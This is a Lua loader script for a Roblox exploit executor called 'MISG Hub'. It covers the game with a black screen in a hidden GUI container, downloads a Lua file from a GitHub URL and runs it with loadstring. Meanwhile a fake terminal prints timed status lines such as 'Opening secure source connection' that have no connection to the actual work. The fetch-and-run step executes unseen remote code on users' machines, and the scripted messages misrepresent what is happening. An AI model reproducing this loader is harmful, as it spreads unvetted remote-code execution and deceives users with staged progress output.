local CoreGui = game:GetService("CoreGui")

local CONFIG = {
    GuiName = "Misg_Hub",
    MapLoaderUrl = "https://github.com/jn5ncjzj7j-byte/Scripts/raw/refs/heads/main/1/map.lua",
    DiscordLink = "https://discord.gg/dZjcYQN9xe",
    MinLoadingDuration = 10,
    MaxLoadingDuration = 90,
}

local function create(className, props, children)
    local inst = Instance.new(className)
    for key, value in pairs(props or {}) do
        inst[key] = value
    end
    for _, child in ipairs(children or {}) do
        child.Parent = inst
    end
    return inst
end

local function getProtectedParent()
    local ok, parent = pcall(function()
        return (gethui and gethui()) or (get_hidden_gui and get_hidden_gui())
    end)
    return (ok and parent) or CoreGui
end

local parent = getProtectedParent()
if parent:FindFirstChild(CONFIG.GuiName) then
    return
end

local gui = create("ScreenGui", {
    Name = CONFIG.GuiName,
    IgnoreGuiInset = true,
    ResetOnSpawn = false,
    DisplayOrder = 999999,
    ZIndexBehavior = Enum.ZIndexBehavior.Global,
})

local blackScreen = create("Frame", {
    Name = "BlackScreen",
    Size = UDim2.fromScale(1, 1),
    Position = UDim2.fromOffset(0, 0),
    BackgroundColor3 = Color3.new(0, 0, 0),
    BorderSizePixel = 0,
    Active = true,
    ZIndex = 1,
    Parent = gui,
})

local terminal = create("TextLabel", {
    Name = "TerminalOutput",
    Position = UDim2.fromOffset(14, 14),
    Size = UDim2.new(1, -28, 1, -64),
    BackgroundTransparency = 1,
    Text = "",
    TextColor3 = Color3.fromRGB(220, 220, 220),
    TextSize = 14,
    Font = Enum.Font.Code,
    TextXAlignment = Enum.TextXAlignment.Left,
    TextYAlignment = Enum.TextYAlignment.Top,
    TextWrapped = false,
    RichText = true,
    ZIndex = 2,
    Parent = blackScreen,
})

local progress = create("TextLabel", {
    Name = "DownloadProgress",
    Position = UDim2.new(0, 14, 1, -38),
    Size = UDim2.new(1, -28, 0, 22),
    BackgroundTransparency = 1,
    Text = "",
    TextColor3 = Color3.fromRGB(100, 230, 130),
    TextSize = 13,
    Font = Enum.Font.Code,
    TextXAlignment = Enum.TextXAlignment.Left,
    ZIndex = 2,
    Parent = blackScreen,
})

gui.Parent = parent

local GREEN = "rgb(100,230,130)"
local YELLOW = "rgb(255,210,80)"
local RED = "rgb(255,90,90)"
local WHITE = "rgb(225,225,225)"
local lines = {}

local function escapeRichText(value)
    value = tostring(value)
    value = value:gsub("&", "&amp;")
    value = value:gsub("<", "&lt;")
    value = value:gsub(">", "&gt;")
    return value
end

local function log(kind, message)
    local color = GREEN
    local tag = " OK "
    if kind == "WARNING" then
        color = YELLOW
        tag = "WARN"
    elseif kind == "ERROR" then
        color = RED
        tag = "FAIL"
    end

    table.insert(lines, '<font color="' .. color .. '">[' .. tag .. ']</font> <font color="' .. WHITE .. '">' .. escapeRichText(message) .. '</font>')
    while #lines > 22 do
        table.remove(lines, 1)
    end
    terminal.Text = table.concat(lines, "\n")
end

local function setProgress(value, message)
    local width = 24
    local filled = math.floor(width * math.clamp(value, 0, 1))
    progress.Text = "[" .. string.rep("=", filled) .. string.rep(" ", width - filled) .. "] " .. tostring(math.floor(value * 100)) .. "%  " .. message
end

local function loadMap()
    local source = game:HttpGet(CONFIG.MapLoaderUrl, true)
    local fn, compileErr = loadstring(source)
    if not fn then
        error(compileErr or "Failed to compile map script", 0)
    end
    fn()
end

log("VALID", "MISG Hub terminal initialized")
log("VALID", "Preparing game environment")
log("WARNING", "Connecting to MISG source")
setProgress(0, "CONNECTING")

local loadFinished = false
local loadSucceeded = false
local loadError = nil

task.spawn(function()
    local ok, err = pcall(loadMap)
    loadSucceeded = ok
    loadError = err
    loadFinished = true
end)

local stages = {
    {at = 0.5, kind = "VALID", text = "Terminal session established"},
    {at = 1.2, kind = "VALID", text = "Checking Roblox runtime environment"},
    {at = 2.0, kind = "VALID", text = "Resolving current game PlaceId"},
    {at = 2.8, kind = "WARNING", text = "Opening secure source connection"},
    {at = 3.6, kind = "VALID", text = "Requesting MISG map manager"},
    {at = 4.4, kind = "VALID", text = "Map manager source received"},
    {at = 5.2, kind = "VALID", text = "Compiling map manager"},
    {at = 6.0, kind = "WARNING", text = "Waiting for game assets and runtime readiness"},
    {at = 7.0, kind = "VALID", text = "Checking supported map configuration"},
    {at = 8.0, kind = "VALID", text = "Starting selected map module"},
    {at = 9.0, kind = "VALID", text = "Executing map initialization sequence"},
}

local startTime = os.clock()
local nextStage = 1
local spinnerFrames = {"|", "/", "-", "\\"}
local spinnerIndex = 1
local lastHeartbeat = 0
local lastProgressUpdate = 0

log("VALID", "MISG Hub bootstrap sequence started")
log("VALID", "Target: " .. tostring(game.PlaceId))
log("VALID", "Mode: map manager")
log("WARNING", "Please keep this session open while initialization runs")

while true do
    local elapsed = os.clock() - startTime

    while nextStage <= #stages and elapsed >= stages[nextStage].at do
        log(stages[nextStage].kind, stages[nextStage].text)
        nextStage += 1
    end

    if elapsed - lastProgressUpdate >= 0.12 then
        spinnerIndex = (spinnerIndex % #spinnerFrames) + 1
        local seconds = math.floor(elapsed)
        local activity = loadFinished and "FINALIZING" or "INITIALIZING"
        progress.Text = "[" .. spinnerFrames[spinnerIndex] .. "] " .. activity .. "  " .. seconds .. "s elapsed"
        lastProgressUpdate = elapsed
    end

    if elapsed - lastHeartbeat >= 2.5 then
        if loadFinished then
            if loadSucceeded then
                log("VALID", "Map manager returned control successfully")
            else
                log("ERROR", "Map initialization failed: " .. tostring(loadError))
                log("WARNING", "Support: " .. CONFIG.DiscordLink)
            end
        else
            log("WARNING", "Still waiting for map initialization to finish (" .. math.floor(elapsed) .. "s)")
        end
        lastHeartbeat = elapsed
    end

    if loadFinished and elapsed >= CONFIG.MinLoadingDuration then
        break
    end

    if elapsed >= CONFIG.MaxLoadingDuration then
        log("ERROR", "Initialization exceeded the 90-second display limit")
        log("WARNING", "The map task may still be running in the background")
        log("WARNING", "Support: " .. CONFIG.DiscordLink)
        break
    end

    task.wait(0.05)
end

if loadFinished and loadSucceeded then
    log("VALID", "MISG startup completed successfully")
    progress.Text = "[OK] COMPLETE  " .. math.floor(os.clock() - startTime) .. "s"
elseif loadFinished then
    progress.Text = "[FAIL] INITIALIZATION FAILED"
else
    progress.Text = "[WARN] WAITING LIMIT REACHED"
end

task.wait(1)
gui:Destroy()

if loadFinished and not loadSucceeded then
    warn("MISG Loader Error: " .. tostring(loadError))
end
